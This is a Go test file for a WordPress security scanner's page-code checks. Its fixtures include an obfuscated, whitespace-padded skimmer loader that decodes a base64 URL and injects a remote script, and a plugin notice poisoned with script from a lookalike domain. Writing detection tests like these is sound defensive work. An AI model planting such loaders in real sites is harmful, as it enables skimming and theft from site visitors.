package agent

import (
	"context"
	"encoding/json"
	"errors"
	"strings"
	"testing"
	"time"

	"github.com/JCO-Digital/jman/internal/agent/scan"
	"github.com/JCO-Digital/jman/internal/models"
)

const gtagSnippet = "<!-- Google tag (gtag.js) -->\n<script async src=\"https://www.googletagmanager.com/gtag/js?id=AW-1\"></script>\n<script>window.dataLayer = window.dataLayer || []; function gtag(){dataLayer.push(arguments);} gtag('js', new Date()); gtag('config', 'AW-1');</script>"

// skimmerLoader is the shape of a client site's skimmer loader, cut short (the
// whole one is in the scan package's tests).
const skimmerLoader = `<script>o=["createElement","script","src","Ly9kZWZzaGxkLmNvbS9qcy9jb3JlLmpzP3YyLjE"];var e=document[o[0]](o[1]);e[o[2]]=atob(o[3]);document.body.appendChild(e);</script>`

// setPageCode makes the sites' page code read as code, or fail with err.
func setPageCode(t *testing.T, code map[string]string, err error) {
	t.Helper()
	b, _ := json.Marshal(code)
	readPageCode = func(context.Context, siteIdentity, string) (string, error) {
		return "PHP Notice: something\n" + string(b), err
	}
}

func rules(findings []models.ScanFinding) []string {
	var got []string
	for _, f := range findings {
		got = append(got, f.Rule+" "+f.Severity)
	}
	return got
}

// Page code is part of the scan: a skimmer added to Divi's body code is a
// change and suspicious, a failed read changes nothing, and cleaning it
// clears the finding.
func TestScanPageCode(t *testing.T) {
	root, stateDir := t.TempDir(), t.TempDir()
	writeSiteFile(t, root, "index.php", "<?php")
	stubScan(t, map[string]string{"a.example": root})
	manifest := scanManifest("a.example")
	manifest.Sites[0].IsWordpress = true
	at := time.Now()
	run := func() *models.AgentScan {
		t.Helper()
		at = at.Add(2 * time.Hour)
		scans, done := collectScansForSites(context.Background(), stateDir, manifest, at)
		saveScans(stateDir, done, at)
		return scans["id-a"]
	}
	body := "divi_integration_body"
	path := scan.PageCodePrefix + "et_divi/" + body

	setPageCode(t, map[string]string{"et_divi/" + body: gtagSnippet}, nil)
	if first := run(); len(first.Findings) != 0 {
		t.Fatalf("first scan findings = %+v", first.Findings)
	}

	setPageCode(t, map[string]string{"et_divi/" + body: gtagSnippet + strings.Repeat("\n", 50) + skimmerLoader}, nil)
	second := run()
	if got := strings.Join(rules(second.Findings), ", "); got != "page-code-change medium, page-code-suspicious high" {
		t.Fatalf("second scan findings = %s", got)
	}
	if f := second.Findings[1]; f.Path != path || !strings.Contains(f.Detail, "encoded-script-loader") || !strings.Contains(f.Detail, "padded-script") {
		t.Fatalf("suspicious finding = %+v", f)
	}

	setPageCode(t, nil, errors.New("wp-cli failed"))
	if third := run(); len(third.Findings) != 0 || len(third.Cleared) != 0 {
		t.Fatalf("scan with unreadable page code = %+v", third)
	}

	setPageCode(t, map[string]string{"et_divi/" + body: gtagSnippet}, nil)
	fourth := run()
	if got := strings.Join(rules(fourth.Findings), ", "); got != "page-code-change medium" {
		t.Fatalf("fourth scan findings = %s", got)
	}
	cleared := map[string]string{}
	for _, c := range fourth.Cleared {
		cleared[c.Rule] = c.Detail
	}
	if cleared[scan.RulePageCodeSuspicious] != scan.ClearedReplaced {
		t.Fatalf("cleared = %+v", fourth.Cleared)
	}
}

// A baseline from before page code was read takes the page code in without
// reporting it as changed, but a skimmer already there is reported.
func TestScanPageCodeAfterUpgrade(t *testing.T) {
	root, stateDir := t.TempDir(), t.TempDir()
	writeSiteFile(t, root, "index.php", "<?php")
	stubScan(t, map[string]string{"a.example": root})
	manifest := scanManifest("a.example")
	manifest.Sites[0].IsWordpress = true
	at := time.Now()

	// The older agent read no page code.
	setPageCode(t, nil, errors.New("not read yet"))
	scans, done := collectScansForSites(context.Background(), stateDir, manifest, at)
	saveScans(stateDir, done, at)
	if scans["id-a"] == nil {
		t.Fatal("no first scan")
	}

	setPageCode(t, map[string]string{
		"et_divi/divi_integration_body": gtagSnippet + strings.Repeat("\n", 50) + skimmerLoader,
		"widget_text/4":                 "<div class=\"TA_selfserveprop\"></div><script src=\"https://www.jscache.com/wejs?wtype=selfserveprop\"></script>",
	}, nil)
	at = at.Add(2 * time.Hour)
	scans, _ = collectScansForSites(context.Background(), stateDir, manifest, at)
	if got := strings.Join(rules(scans["id-a"].Findings), ", "); got != "page-code-suspicious high" {
		t.Fatalf("findings after upgrade = %s", got)
	}
}

// A site that isn't WordPress has no page code to read.
func TestScanPageCodeSkipsOtherSites(t *testing.T) {
	root, stateDir := t.TempDir(), t.TempDir()
	writeSiteFile(t, root, "index.html", "<html></html>")
	stubScan(t, map[string]string{"a.example": root})
	readPageCode = func(context.Context, siteIdentity, string) (string, error) {
		t.Fatal("read the page code of a site that isn't WordPress")
		return "", nil
	}
	scans, _ := collectScansForSites(context.Background(), stateDir, scanManifest("a.example"), time.Now())
	if s := scans["id-a"]; s == nil || s.Error != "" {
		t.Fatalf("scan = %+v", s)
	}
}

// Popup Maker's cached notices change when its vendor changes the feed, so
// a new or expired notice isn't a finding; one with script in it is.
func TestScanNoticeFeed(t *testing.T) {
	root, stateDir := t.TempDir(), t.TempDir()
	writeSiteFile(t, root, "index.php", "<?php")
	stubScan(t, map[string]string{"a.example": root})
	manifest := scanManifest("a.example")
	manifest.Sites[0].IsWordpress = true
	at := time.Now()
	run := func() *models.AgentScan {
		t.Helper()
		at = at.Add(2 * time.Hour)
		scans, done := collectScansForSites(context.Background(), stateDir, manifest, at)
		saveScans(stateDir, done, at)
		return scans["id-a"]
	}
	clean := "<p>Keep your plugins up-to-date.</p>"
	poisoned := "<p>Popup Maker 1.24.1 is out.</p><script src=\"https://wpopupmakerr.com/n.js\"></script>"

	setPageCode(t, map[string]string{"pum_plugin_notices/452260": clean}, nil)
	if first := run(); len(first.Findings) != 0 {
		t.Fatalf("first scan findings = %+v", first.Findings)
	}
	setPageCode(t, map[string]string{"pum_plugin_notices/452261": clean}, nil)
	if second := run(); len(second.Findings) != 0 {
		t.Fatalf("rotated notice findings = %+v", second.Findings)
	}
	setPageCode(t, map[string]string{"pum_plugin_notices/491648": poisoned}, nil)
	third := run()
	if got := strings.Join(rules(third.Findings), ", "); got != "page-code-suspicious high" {
		t.Fatalf("poisoned notice findings = %s", got)
	}
	if f := third.Findings[0]; f.Path != scan.NoticeFeedPrefix+"491648" || !strings.Contains(f.Detail, "known-ioc") || !strings.Contains(f.Detail, "notice-script") {
		t.Fatalf("finding = %+v", f)
	}
}
